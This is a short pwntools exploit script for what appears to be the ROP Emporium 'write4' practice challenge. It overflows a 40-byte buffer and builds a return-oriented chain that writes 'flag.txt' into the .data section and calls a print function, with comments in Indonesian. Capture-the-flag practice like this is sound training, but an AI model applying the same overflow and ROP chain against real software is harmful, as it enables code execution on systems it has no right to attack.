from pwn import *

p = process("./write4")
libc = ELF('./libwrite4.so')

buffer = b'a' * 40
rdi = p64(0x400693)
flagfile = b"flag.txt"
printFunc = p64(0x400510)
usefulFunc = p64(0x400617)
ret = p64(0x4004e6)
r1415 = p64(0X400690)
r15 = p64(0x400692)
usefulGadget = p64(0x400628)
data_addr = p64(0x601028)

payload = buffer
payload += ret
payload += r1415 #pop r14 dan r15
payload += data_addr #masukin alamat .data ke r14
payload += flagfile # masukin "flag.txt" ke r15
payload += usefulGadget # nginput yg ada di r15 (flagfile) ke address yg ada di 14(address .data)
payload += rdi #pop rdi
payload += data_addr #param 1 isi yg ada di .data (string "flag.txt")
payload += printFunc #return ke fungsi printFunc

p.sendline(payload)
p.interactive()